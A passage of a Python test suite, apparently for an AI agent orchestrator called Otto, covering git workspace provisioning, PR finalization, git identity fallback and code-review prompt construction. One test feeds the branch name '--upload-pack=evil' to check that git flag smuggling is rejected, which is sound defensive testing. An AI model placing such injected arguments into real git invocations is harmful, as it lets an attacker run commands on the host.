        managed = os.path.join(tmp, "shallow", "src")     # resolved by its directory name
        subprocess.run(["git", "clone", "-q", "--depth", "1", "file://" + bare, managed],
                       check=True, capture_output=True, text=True)
        self._register(tmp, managed)
        self._ws_root(tmp)

        info = self.ws.provision("src", "wf-mb-2", from_branch=True, branch="feat")
        git = lambda *a: subprocess.run(["git", "-C", info["path"], *a],   # noqa: E731
                                        capture_output=True, text=True)
        self.assertEqual(git("merge-base", "HEAD", "origin/main").returncode, 0)
        self.assertEqual(git("diff", "--name-only", "origin/main...HEAD").stdout.split(),
                         ["pr.txt"])

    def test_from_branch_survives_a_checkout_without_a_local_default_branch(self):
        """`_default_branch` reads `origin/HEAD`, but a local-path clone offers only the
        checkout's `refs/heads` — with local `main` deleted, `--branch main` cannot clone. A
        from_branch round still has its PR branch, so it must not lose its checkout over it."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        checkout, _ = self._git_repo_with_remote(tmp)
        self._pr_off_the_old_base(tmp)
        for a in (["checkout", "-qb", "other"], ["branch", "-qD", "main"]):
            subprocess.run(["git", "-C", checkout, *a], check=True, capture_output=True)
        self._register(tmp, checkout)
        self._ws_root(tmp)

        info = self.ws.provision("src", "wf-mb-3", from_branch=True, branch="feat")
        self.assertEqual(info["branch"], "feat")
        self.assertTrue(os.path.isfile(os.path.join(info["path"], "pr.txt")))

    def test_provision_rejects_flag_smuggling_branch_and_cleans_up(self):
        # `branch` on a from_branch=True re-provision can arrive from client-supplied chat state
        # — must never reach the git fetch/checkout argv unvalidated, and a rejected provision
        # must not leave a partial clone behind.
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        with self.assertRaises(ValueError):
            self.ws.provision("src", "wf-inject", from_branch=True, branch="--upload-pack=evil")
        self.assertFalse(os.path.isdir(self.ws.workspace_path("wf-inject")))

    def test_finalize_reports_no_changes_in_isolated_clone(self):
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-test-2")
        out = self.ws.finalize("wf-test-2", title="t", base_head=info["head"])
        self.assertFalse(out["pushed"])
        self.assertIsNone(out["pr_url"])
        self.assertEqual(out["detail"], "no changes in the isolated clone")

    def _body_edited(self, last_edited, since="2026-12-21T01:10:00+00:00"):
        calls = iter([(0, "27\n", ""), (0, last_edited + "\n", "")])
        with mock.patch.object(self.ws, "_git_origin", return_value="https://github.com/o/r"), \
                mock.patch.object(self.ws, "_run", side_effect=lambda *a, **k: next(calls)):
            return self.ws._pr_body_edited_since("/x", "otto/b", since)

    def test_a_pr_description_edited_during_the_fix_round_counts(self):
        self.assertTrue(self._body_edited("2026-12-21T01:15:05Z"))

    def test_a_pr_description_edited_before_the_fix_round_does_not(self):
        self.assertFalse(self._body_edited("2026-12-21T01:04:43Z"))
        self.assertFalse(self._body_edited(""))
        self.assertFalse(self._body_edited("2026-12-21T01:15:05Z", since=None))

    def test_agent_pr_surfaces_capability_opened_pr(self):
        # A capability that drove its own git (branch `22`, `gh pr create`) leaves the clone on
        # a non-Otto branch. finalize must surface THAT PR instead of "no changes".
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-test-3")
        # Simulate the capability's own branch (Otto's branch stays untouched)
        subprocess.run(["git", "-C", info["path"], "checkout", "-qb", "22"], check=True,
                       capture_output=True, text=True)
        # Stub the GitHub bits: pretend origin is GitHub and the branch has an open PR.
        real_run, real_origin = self.ws._run, self.ws._git_origin
        self.ws._git_origin = lambda p: "https://github.com/o/r.git"
        def fake_run(args, **kw):
            if args[:1] == ["gh"] and "pr" in args and "list" in args:
                return (0, "https://github.com/o/r/pull/24", "")
            return real_run(args, **kw)
        self.ws._run = fake_run
        self.addCleanup(setattr, self.ws, "_run", real_run)
        self.addCleanup(setattr, self.ws, "_git_origin", real_origin)
        out = self.ws.finalize("wf-test-3", title="t", base_head=info["head"])
        self.assertEqual(out["pr_url"], "https://github.com/o/r/pull/24")
        self.assertEqual(out["branch"], "22")
        self.assertEqual(out["detail"], "opened by the capability")

    def test_capability_pr_wins_even_when_ottos_branch_also_has_work(self):
        # web-2f640059: sre-minion opened a properly stacked #355 -> #356 on its own branches AND
        # left work on Otto's branch. finalize checked for a capability PR only when Otto's branch
        # was EMPTY, so it pushed otto/<run> and opened #357 too — a duplicate of #355, against
        # master, outside the stack, with the phasing dropped. One run must yield one PR.
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-dup-1")
        # The capability's own branch, with its own commit...
        subprocess.run(["git", "-C", info["path"], "checkout", "-qb", "cap-branch"], check=True,
                       capture_output=True, text=True)
        # ...and real work left on OTTO's branch too (the case that used to duplicate).
        subprocess.run(["git", "-C", info["path"], "checkout", "-q", "otto/wf-dup-1"], check=True,
                       capture_output=True, text=True)
        with open(os.path.join(info["path"], "new.txt"), "w") as f:
            f.write("otto's own change\n")
        real_run, real_origin = self.ws._run, self.ws._git_origin
        self.ws._git_origin = lambda p: "https://github.com/o/r.git"
        created = []

        def fake_run(args, **kw):
            if args[:1] == ["gh"] and "pr" in args and "list" in args:
                return (0, "https://github.com/o/r/pull/355", "")
            if args[:1] == ["gh"] and "pr" in args and "create" in args:
                created.append(args)
                return (0, "https://github.com/o/r/pull/357", "")
            if args[:2] == ["git", "-C"] and "push" in args:
                return (0, "", "")
            return real_run(args, **kw)
        self.ws._run = fake_run
        self.addCleanup(setattr, self.ws, "_run", real_run)
        self.addCleanup(setattr, self.ws, "_git_origin", real_origin)
        out = self.ws.finalize("wf-dup-1", title="t", base_head=info["head"])
        self.assertEqual(created, [], "finalize opened a SECOND PR alongside the capability's")
        self.assertEqual(out["pr_url"], "https://github.com/o/r/pull/355")
        self.assertTrue(out["pushed"], "Otto's branch should still be pushed so work isn't lost")

    def test_a_pr_open_on_the_default_branch_is_not_the_capabilitys(self):
        # Issue #38: a fresh clone leaves TWO local refs — the default branch it was cloned on
        # and `otto/<run>`. `_agent_pr` excluded only Otto's, so in any repo with an open PR
        # whose head IS the default branch (main->production, release-branch flows) every run
        # resolved that stranger's PR as "opened by the capability": no `gh pr create`, a
        # colleague's URL reported as the deliverable, and review/QA keyed on their diff.
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-base-pr")
        self.assertTrue(info["base"], "provision must report the branch it cloned")
        with open(os.path.join(info["path"], "new.txt"), "w") as f:
            f.write("otto's own change\n")
        real_run, real_origin = self.ws._run, self.ws._git_origin
        self.ws._git_origin = lambda p: "https://github.com/o/r.git"
        listed, created = [], []

        def fake_run(args, **kw):
            if args[:1] == ["gh"] and "pr" in args and "list" in args:
                listed.append(args[args.index("--head") + 1])
                return (0, "https://github.com/o/r/pull/1", "")   # a PR on EVERY branch asked
            if args[:1] == ["gh"] and "pr" in args and "create" in args:
                created.append(args)
                return (0, "https://github.com/o/r/pull/2", "")
            if args[:2] == ["git", "-C"] and "push" in args:
                return (0, "", "")
            return real_run(args, **kw)
        self.ws._run = fake_run
        self.addCleanup(setattr, self.ws, "_run", real_run)
        self.addCleanup(setattr, self.ws, "_git_origin", real_origin)
        out = self.ws.finalize("wf-base-pr", title="t", base_head=info["head"])
        self.assertNotIn(info["base"], listed,
                         "the clone's own base branch was probed for a capability PR")
        self.assertEqual(len(created), 1, "Otto's own PR was skipped for a stranger's")
        self.assertEqual(out["pr_url"], "https://github.com/o/r/pull/2")
        self.assertEqual(out["branch"], "otto/wf-base-pr")

    def test_a_branch_still_on_the_base_tip_is_not_the_capabilitys(self):
        # Belt and braces for a clone provisioned before `otto.baseBranch` was recorded: a
        # branch whose tip is still the base commit was created by nobody.
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-base-tip")
        subprocess.run(["git", "-C", info["path"], "config", "--unset", "otto.baseBranch"],
                       check=True, capture_output=True, text=True)
        subprocess.run(["git", "-C", info["path"], "branch", "stale-ref", info["head"]],
                       check=True, capture_output=True, text=True)
        real_run, real_origin = self.ws._run, self.ws._git_origin
        self.ws._git_origin = lambda p: "https://github.com/o/r.git"
        self.ws._run = lambda args, **kw: (
            (0, "https://github.com/o/r/pull/1", "")
            if args[:1] == ["gh"] and "pr" in args and "list" in args else real_run(args, **kw))
        self.addCleanup(setattr, self.ws, "_run", real_run)
        self.addCleanup(setattr, self.ws, "_git_origin", real_origin)
        self.assertIsNone(self.ws._agent_pr(info["path"], exclude=info["branch"],
                                            base_head=info["head"]))

    def _finalize_with_failing_pr_create(self, create_err, pr_view_url=""):
        """finalize on a clone with real work, where `gh pr create` fails. Returns its dict."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)
        self._register(tmp, repo)
        orig_ws = self.ws.WORKSPACES
        self.ws.WORKSPACES = os.path.join(tmp, "workspaces")
        self.addCleanup(setattr, self.ws, "WORKSPACES", orig_ws)
        info = self.ws.provision("src", "wf-test-4")
        with open(os.path.join(info["path"], "new.txt"), "w") as f:
            f.write("work\n")
        real_run, real_origin = self.ws._run, self.ws._git_origin
        self.ws._git_origin = lambda p: "https://github.com/o/r.git"

        def fake_run(args, **kw):
            if args[:1] == ["gh"] and "create" in args:
                return (1, "", create_err)
            if args[:1] == ["gh"] and "view" in args:
                return (0, pr_view_url, "") if pr_view_url else (1, "", "no pr")
            if args[:2] == ["git", "-C"] and "push" in args:
                return (0, "", "")
            return real_run(args, **kw)
        self.ws._run = fake_run
        self.addCleanup(setattr, self.ws, "_run", real_run)
        self.addCleanup(setattr, self.ws, "_git_origin", real_origin)
        return self.ws.finalize("wf-test-4", title="t", base_head=info["head"])

    def test_finalize_recovers_pr_url_when_the_capability_already_opened_it(self):
        # The capability drove its own git on OTTO's branch, so `gh pr create` fails with
        # "already exists". Dropping the URL sends a run WITH an open PR to Blocked and skips
        # the review loop (both key on pr_url) — `gh pr view` is the authoritative recovery.
        out = self._finalize_with_failing_pr_create(
            'a pull request for branch "otto/wf-test-4" into branch "master" already exists:\n'
            "https://github.com/o/r/pull/343",
            pr_view_url="https://github.com/o/r/pull/343")
        self.assertTrue(out["pushed"])
        self.assertEqual(out["pr_url"], "https://github.com/o/r/pull/343")
        self.assertEqual(out["detail"], "opened by the capability")

    def test_finalize_recovers_pr_url_from_stderr_when_gh_view_fails(self):
        out = self._finalize_with_failing_pr_create(
            'a pull request for branch "otto/wf-test-4" into branch "master" already exists: '
            "https://github.com/o/r/pull/343.")
        self.assertEqual(out["pr_url"], "https://github.com/o/r/pull/343")

    def test_finalize_keeps_pr_url_none_on_an_unrelated_create_failure(self):
        # A URL in the stderr of some OTHER failure (docs link, auth help) must not be
        # mistaken for a PR — the run genuinely has no PR and belongs in Blocked.
        out = self._finalize_with_failing_pr_create(
            "GraphQL: Resource not accessible by integration. See "
            "https://docs.github.com/rest/pulls for help")
        self.assertTrue(out["pushed"])
        self.assertIsNone(out["pr_url"])
        self.assertIn("PR not opened", out["detail"])

    def test_finalize_commits_on_a_machine_with_no_git_identity(self):
        """A fresh machine has no `user.name`/`user.email`, and neither does any CI runner.

        `git commit` hard-fails there ("Author identity unknown"), `_finalize` reads a non-zero
        rc as `committed=False`, and repo mode then goes SILENT: no commit, no push, no PR, and
        a result that still names a workspace. Nothing raises. Found by running this suite on
        GitHub Actions, where six workspace tests went red against a green laptop — the laptop
        had a global identity and the runner did not. `_identity` fills the gap and only the gap.

        The clone `provision` makes carries no local config, so stripping the env is enough to
        reproduce: HOME redirected, both GIT_CONFIG_* pointed at an empty file."""
        empty = os.path.join(tempfile.mkdtemp(prefix="otto-nogit-"), "none")
        with mock.patch.dict(os.environ, {"HOME": os.path.dirname(empty),
                                          "GIT_CONFIG_GLOBAL": empty,
                                          "GIT_CONFIG_SYSTEM": empty}):
            # UNSET, not empty-string: git reads `GIT_AUTHOR_NAME=""` as a set-but-blank
            # identity and fails even where config would have answered — which would break
            # the fixture's own setup commits and prove nothing about the clone.
            for k in ("GIT_AUTHOR_NAME", "GIT_AUTHOR_EMAIL",
                      "GIT_COMMITTER_NAME", "GIT_COMMITTER_EMAIL", "EMAIL"):
                os.environ.pop(k, None)
            # the guard itself must agree there is nothing for a fresh clone to inherit
            self.assertTrue(self.ws._identity(os.path.dirname(empty)),
                            "no identity should resolve here")
            out = self._finalize_with_failing_pr_create(
                'a pull request for branch "otto/wf-test-4" into branch "master" already '
                "exists:\nhttps://github.com/o/r/pull/343",
                pr_view_url="https://github.com/o/r/pull/343")
        self.assertTrue(out["committed"], "the work was never committed: " + str(out["detail"]))
        self.assertTrue(out["pushed"])

    def test_finalize_does_not_stamp_otto_over_a_real_git_identity(self):
        """The fallback must never displace a configured operator. `-c user.*` always WINS over
        config, so passing it unconditionally would author every repo-mode PR as "Otto" on
        exactly the machines that were set up correctly — a quieter regression than the bug."""
        tmp = tempfile.mkdtemp(prefix="otto-ws-")
        self.addCleanup(shutil.rmtree, tmp, True)
        repo = self._git_repo(tmp)                       # sets user.name/user.email locally
        self.assertEqual(self.ws._identity(repo), [])

    def test_diff_flags_head_move_or_dirty_flip(self):
        # In-place edit detection (#59) — pure comparison of two snapshots.
        before = {"r": {"head": "aaa", "dirty": False, "path": "/r"}}
        # HEAD moved (a commit) -> flagged
        self.assertEqual([c["name"] for c in self.ws.diff(before, {"r": {"head": "bbb", "dirty": False, "path": "/r"}})], ["r"])
        # dirty-state flipped (uncommitted edit) -> flagged
        self.assertEqual([c["name"] for c in self.ws.diff(before, {"r": {"head": "aaa", "dirty": True, "path": "/r"}})], ["r"])
        # unchanged -> not flagged
        self.assertEqual(self.ws.diff(before, {"r": {"head": "aaa", "dirty": False, "path": "/r"}}), [])
        # a repo only present after (no baseline) is ignored, not falsely flagged
        self.assertEqual(self.ws.diff(before, {"r": {"head": "aaa", "dirty": False, "path": "/r"},
                                               "new": {"head": "x", "dirty": False, "path": "/n"}}), [])

    def test_a_change_the_run_never_touched_is_the_operators_not_the_runs(self):
        """A live checkout is the operator's workspace too: their commit mid-run read as an
        in-place edit by a run that never named the repo (web-43fd99f5, 2026-11-10)."""
        ch = [{"name": "infra", "path": "/r/infra"}]
        self.assertEqual(self.ws.attribute(ch, ['{"command": "gh issue view 1"}']), [])
        self.assertEqual(self.ws.attribute(ch, ['{"command": "cd /r/infra3 && ls"}']), [])
        self.assertEqual(self.ws.attribute(ch, ['{"command": "cd /r/infra && git commit"}']), ch)
        self.assertEqual(self.ws.attribute(ch, ['{"file_path": "/r/infra/main.tf"}']), ch)
        self.assertEqual(self.ws.attribute(ch, None), ch)                # no transcript: kept

    def test_run_actions_reads_tool_calls_cwd_and_descendants_never_prose(self):
        """A plan step or swarm child runs in the parent's window with no snapshot of its own,
        and a project cap edits its OWN checkout by relative path — both must count."""
        import claude_cli
        tmp = tempfile.mkdtemp(prefix="otto-tr-")
        self.addCleanup(shutil.rmtree, tmp, True)
        lines = {"w-a1.jsonl": [{"type": "otto-meta", "prompt": "/r/x", "cwd": "/r/proj"},
                                {"type": "assistant", "message": {"content": [
                                    {"type": "text", "text": "/r/x"},
                                    {"type": "tool_use", "name": "Bash", "input": {"command": "ls"}}]}}],
                 "w-a2.jsonl": [{"type": "otto-meta", "cwd": None},
                                {"type": "item.completed",
                                 "item": {"type": "command_execution", "command": "pwd"}}],
                 "w-s1-a1.jsonl": [{"type": "assistant", "message": {"content": [
                     {"type": "tool_use", "name": "Bash", "input": {"command": "child"}}]}}],
                 "w-d1-a1.jsonl": [{"type": "assistant", "message": {"content": [
                     {"type": "tool_use", "name": "Bash", "input": {"command": "delegated"}}]}}],
                 "w-plan.jsonl": [{"type": "assistant", "message": {"content": [
                     {"type": "tool_use", "name": "Bash", "input": {"command": "preview"}}]}}],
                 "wx-a1.jsonl": [{"type": "assistant", "message": {"content": [
                     {"type": "tool_use", "name": "Bash", "input": {"command": "other"}}]}}]}
        for name, evs in lines.items():
            with open(os.path.join(tmp, name), "w") as f:
                f.write("\n".join(json.dumps(e) for e in evs) + "\nnot json\n")
        with mock.patch.object(claude_cli, "TRANSCRIPTS", tmp):
            got = self.ws.run_actions("w")
            self.assertIsNone(self.ws.run_actions("nope"))
        self.assertEqual(sorted(got), ['"/r/proj"', '"pwd"', '{"command": "child"}', '{"command": "ls"}'])
        self.assertEqual(self.ws.attribute([{"name": "p", "path": "/r/proj"}], got),
                         [{"name": "p", "path": "/r/proj"}])

    @unittest.skipUnless(_HAS_TEMPORAL, "temporalio not installed")
    def test_snapshot_activity_refreshes_before_it_snapshots(self):
        """`refresh_repos` hard-resets a managed clone mid-run, moving its HEAD. Taken before it,
        the baseline made that move read as an in-place edit on every read-only run."""
        order = []
        with mock.patch.object(workspace, "refresh_repos", side_effect=lambda *a, **k: order.append("refresh")), \
                mock.patch.object(workspace, "snapshot", side_effect=lambda: order.append("snap") or {}):
            activities.snapshot_repos({})
        self.assertEqual(order, ["refresh", "snap"])


class ChatGitIdentityForwardingTests(unittest.TestCase):
    """A repo-mode chat is continuable only if its git identity was RECORDED, and that crosses
    three layers (workflow payload -> record_chat activity -> chats.finish_run). A layer that
    drops it is invisible: the run succeeds, the PR opens, and only the FOLLOW-UP fails — with an
    empty reply, which reads like the model having nothing to say. Measured on web-7e400cb0
    (2026-08-05): the workflow payload never carried the fields at all, so the retry's chat stored
    repo=None/git_run_id=None while its audit rows said repo=infra. Same shape as the gate
    whitelist test: catch the forgotten hop, not the logic."""

    def _src(self, name):
        with open(os.path.join(os.path.dirname(__file__), name), encoding="utf-8") as f:
            return f.read()

    def _record_chat_payload(self):
        """The payload dict at the `record_chat` activity CALL — anchored on
        `execute_activity(` rather than on an indented `record_chat,`, which also matches the
        import list at the top of the module and silently extracted that instead the moment an
        activity name was added to it (a passing test reading the wrong bytes is worse than a
        failing one)."""
        src = workflow_src()
        i = src.index("execute_activity(\n            record_chat,")
        return src[i:src.index("start_to_close_timeout", i)]

    def test_the_workflow_sends_the_git_identity(self):
        payload = self._record_chat_payload()
        for field in ("repo", "git_run_id"):
            self.assertIn(f'"{field}":', payload,
                          f"_record_chat never sends {field}, so a workflow-opened repo-mode "
                          "chat is not continuable (its follow-up returns no output)")
        # Gated on the run actually being repo-mode — a non-repo chat must store neither, and a
        # bare workflow id here would send every plain chat down the re-provision path.
        self.assertIn("if self._repo else None", payload)

    def test_the_activity_forwards_it_to_the_store(self):
        src = self._src("activities.py")
        i = src.index("chats.finish_run(")
        depth, j = 0, src.index("(", i)
        while True:                                  # the call's own closing paren, not an arg's
            depth += {"(": 1, ")": -1}.get(src[j], 0)
            if depth == 0:
                break
            j += 1
        call = src[i:j + 1]
        for field in ("repo", "git_run_id"):
            self.assertIn(f'{field}=payload.get("{field}")', call,
                          f"record_chat drops {field} between the workflow and chats.finish_run")

    def test_api_continue_falls_back_to_the_stored_identity(self):
        # The client is not the authority: an omitted repo must reach chats.git_identity, not just
        # skip provisioning. Grepped because the Temporal branch of /api/continue can't be driven
        # from a unit test, and the failure is silent (a resume that returns `(no output)`).
        src = server_src()
        i = src.index('params = {"request": body["message"], "resume": body["session_id"]')
        branch = src[i:src.index("wid = ", i)]        # the whole branch, not a fixed-size window
        self.assertIn("chats.git_identity(", branch,
                      "/api/continue trusts the client for repo/git_run_id with no store fallback")
        # The allowlist check must still gate what the fallback produced.
        self.assertLess(branch.index("chats.git_identity("), branch.index("workspace.resolve(repo)"),
                        "the fallback must run BEFORE the allowlist check, not bypass it")

    def test_finish_run_accepts_it(self):
        # The store's own seam — keyword args, so a positional-only signature change is caught too.
        self.assertEqual(
            {"repo", "git_run_id"} & set(inspect.signature(chats.finish_run).parameters),
            {"repo", "git_run_id"})


class ReviewRequestTests(unittest.TestCase):
    """The code-review instruction handed to the review cap is pure, references the PR, forbids
    mutation, and asks for a parseable verdict."""

    def test_includes_pr_repo_and_verdict_contract(self):
        req = engine.review_request("https://github.com/o/r/pull/9", "infra",
                                    "Add a lifecycle block to the S3 bucket")
        self.assertIn("https://github.com/o/r/pull/9", req)
        self.assertIn("infra", req)
        self.assertIn("lifecycle block", req)
        self.assertIn("PASS", req)
        self.assertIn("CHANGES", req)
        self.assertIn("INCONCLUSIVE", req)
        # Review only — must not modify code / push / open a PR itself.
        self.assertIn("Do NOT modify", req)

    def test_omits_repo_clause_when_none(self):
        req = engine.review_request("https://github.com/o/r/pull/9", None, "do a thing")
        self.assertIn("pull/9", req)
        self.assertNotIn("in repo ``", req)


class PriorRoundsNoteTests(unittest.TestCase):
    """A re-review sees earlier rounds' findings and fixes, so it cannot silently demand the
    reverse of a fix it asked for (runbook-rb-e0f48559: round 3 asked to add three regions,
    round 4 called them out of scope)."""

    PRIOR = [{"findings": "declare the three empty regions", "fix": "added us-east-2"}]

    def test_first_round_is_unchanged(self):
        self.assertEqual(engine.review_request("u", "r", "x"),
                         engine.review_request("u", "r", "x", prior=[]))
        self.assertNotIn("follow-up", engine.review_request("u", "r", "x"))

    def test_both_loops_carry_findings_fixes_and_the_no_reversal_rule(self):
        for req in (engine.review_request("u", "r", "x", prior=self.PRIOR),
                    engine.qa_review_request("u", "r", "x", prior=self.PRIOR)):
            self.assertIn("declare the three empty regions", req)
            self.assertIn("added us-east-2", req)
            self.assertIn("Never ask to undo a change an earlier round required", req)
            # Still ends on the verdict contract the judge parses.
            self.assertIn("INCONCLUSIVE", req.rsplit("\n\n", 1)[-1])

    def test_only_a_review_with_a_base_commit_is_scoped_to_the_fix(self):
        scoped = engine.review_request("u", "r", "x", prior=self.PRIOR, since="abc", checkout="/w")
        self.assertIn("`git diff abc HEAD`", scoped)
        self.assertIn("## Follow-ups", scoped)
        self.assertNotIn("should-fix on its own merits", scoped)
        self.assertIn("`/w`", scoped)
        whole = engine.review_request("u", "r", "x", prior=self.PRIOR)
        self.assertIn("should-fix on its own merits", whole)
        self.assertNotIn("git diff", whole)
        self.assertIn("do not clone", whole)            # no clone: gh stays the only source
        self.assertNotIn("git diff", engine.qa_review_request("u", "r", "x", prior=self.PRIOR))

    def test_follow_ups_are_read_from_their_own_section(self):
        import judging
        self.assertEqual(judging.follow_ups("x\n\n## Follow-ups\n- a\n- b\n\n## Could not assess\n"
                                            "- c\n\nPASS"), "- a\n- b")
        self.assertEqual(judging.follow_ups("x\n### **Follow ups**\n- a\n\nCHANGES"), "- a")
        self.assertEqual(judging.follow_ups("## Follow-ups\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\nNone.\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\n- n/a\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\n- a\n\n**Could not assess**\n- b\nPASS"),
                         "- a")
        self.assertEqual(judging.follow_ups("## Follow-ups\n- a\n\nVerdict: PASS."), "- a")
        self.assertEqual(judging.follow_ups("## Follow-ups\n- a\n\n**Verdict:** PASS"), "- a")
        self.assertEqual(judging.follow_ups(
            "## Follow-ups\nNone.\n\n**Could not assess** — nothing.\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\nNo follow-ups.\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\nNone worth raising.\n\nPASS"), "")
        self.assertEqual(judging.follow_ups("## Follow-ups\n**Naming**\n- x\n### wf.py\n- y\n\nPASS"),
                         "**Naming**\n- x\n### wf.py\n- y")
        self.assertEqual(judging.follow_ups("the follow-ups are none\nPASS"), "")
        self.assertEqual(judging.follow_ups(None), "")
        # A real item is never read as the placeholder or as the section's end.
        self.assertEqual(judging.follow_ups("## Follow-ups\nNone of the new helpers have tests.\nPASS"),
                         "None of the new helpers have tests.")
        self.assertEqual(judging.follow_ups("## Follow-ups\n* Verdict parsing is untested\n- b\nPASS"),
                         "* Verdict parsing is untested\n- b")
        self.assertEqual(judging.follow_ups("## Follow-ups\nNone \u2014 the diff is clean.\nPASS"), "")
        # The singular, and a bold or plain label, open the section too.
        self.assertEqual(judging.follow_ups("## Follow-up\n- a\nPASS"), "- a")
        self.assertEqual(judging.follow_ups("x\n**Follow-ups:**\n- a\n\nPASS"), "- a")
        self.assertEqual(judging.follow_ups("x\nFollow-ups:\n- a\n\nVerdict: PASS"), "- a")

    def test_a_scoped_judge_is_told_follow_ups_never_fail(self):
        import judging
        said = []
        with mock.patch.object(judging, "confirm_adverse",
                               side_effect=lambda t, p, *a: said.append(p) or
                               {"verdict": "pass", "critique": ""}):
            judging.judge_review("x", "report")
            judging.judge_review("x", "report", scoped=True)
        self.assertNotIn("never fails the PR", said[0])
        self.assertIn("never fails the PR", said[1])

    def test_only_a_plain_run_of_commits_is_a_fix_range(self):
        with mock.patch.object(workspace, "_run", return_value=(1, "", "")):
            self.assertFalse(workspace.linear_since("/w", "abc"))      # rebased away
        with mock.patch.object(workspace, "_run", side_effect=[(0, "", ""), (0, "1\n", "")]):
            self.assertFalse(workspace.linear_since("/w", "abc"))      # the base came in
        with mock.patch.object(workspace, "_run", side_effect=[(0, "", ""), (0, "0\n", "")]):
            self.assertTrue(workspace.linear_since("/w", "abc"))
        with mock.patch.object(workspace, "_run") as run:
            self.assertFalse(workspace.linear_since("/w", "--flag"))
            self.assertFalse(workspace.linear_since("/w", None))
        run.assert_not_called()

    def test_a_pass_that_died_moves_no_baseline(self):
        self.assertIn('if not out.get("is_error"):\n                    since =', workflow_src())

    def test_follow_ups_survive_every_way_out_of_the_loop(self):
        src = workflow_src()
        self.assertEqual(src.count('getattr(self, "_later", None)'), 2)
        self.assertNotIn('"follow_ups": "', src)

    def test_a_merged_prs_follow_ups_become_an_issue(self):
        import board
        with mock.patch.object(board, "_run", return_value=(0, "https://x/9\n", "")) as run:
            self.assertEqual(board.file_follow_ups("https://github.com/o/r/pull/7", "- a"),
                             "https://x/9")
        self.assertEqual(run.call_args[0][0][:5], ["gh", "issue", "create", "--repo", "o/r"])
        self.assertIn("Review follow-ups from #7", run.call_args[0][0])
        with mock.patch.object(board, "_run") as run:
            self.assertIsNone(board.file_follow_ups("https://github.com/o/r/pull/7", " "))
            self.assertIsNone(board.file_follow_ups("nonsense", "- a"))
        run.assert_not_called()
        with mock.patch.object(board, "_run", return_value=(1, "", "no")):
            self.assertIsNone(board.file_follow_ups("https://github.com/o/r/pull/7", "- a"))

    def test_follow_ups_are_filed_only_after_the_merge(self):
        src = workflow_src()
        merged = src.index("Merged automatically")
        self.assertGreater(src.index("file_follow_ups, {"), merged)
        import worker
        self.assertIn("file_follow_ups", [a.__name__ for a in worker.ACTIVITIES])
        import factory
        self.assertIn("Review follow-ups", factory.SPRINT_BRIEF)

    def test_a_long_round_is_cut_with_a_marker(self):
        req = engine.review_request("u", "r", "x", prior=[{"findings": "f" * 9000, "fix": "ok"}])
        self.assertIn("[CUT at 3000 of 9000 characters", req)


class PrBranchRecoveryTests(unittest.TestCase):
    """Recovering a resumed repo-mode run's branch from the PR its original run opened, when the
    chat didn't record git_branch (agent-managed branch / older chat). Exact, never a guess, and
    strictly scoped to the same repo so a follow-up can't push to another repo's PR."""

    def test_pr_url_from_run_extracts_freshest(self):
        import engine
        entries = [
            {"workflow": "web-1",
             "result": "**Opened draft PR** in `infra`: https://github.com/o/r/pull/12"},
            {"workflow": "web-2",
             "result": "**PR** in `infra` (opened by the capability on branch `443`): "
                       "https://github.com/o/other/pull/99"},
            {"workflow": "web-1",
             "result": "**Updated PR** on `otto/web-1`: https://github.com/o/r/pull/12"},
        ]
        # The per-run lookup goes through the `workflow` index now (issue #57), so the seam is
        # the wid-scoped reader — the filtering this used to do in Python is the SQL WHERE.
        orig = engine.content_entries_for
        engine.content_entries_for = lambda wid: [e for e in entries if e["workflow"] == wid]
        try:
            self.assertEqual(engine.pr_url_from_run("web-1"), "https://github.com/o/r/pull/12")
            self.assertEqual(engine.pr_url_from_run("web-2"), "https://github.com/o/other/pull/99")
            self.assertIsNone(engine.pr_url_from_run("web-3"))
            self.assertIsNone(engine.pr_url_from_run(None))
        finally:
            engine.content_entries_for = orig

    def test_pr_url_from_run_ignores_unopened_mention(self):
        """A run that only CITES a blocking/related PR as context — never opening or pushing to
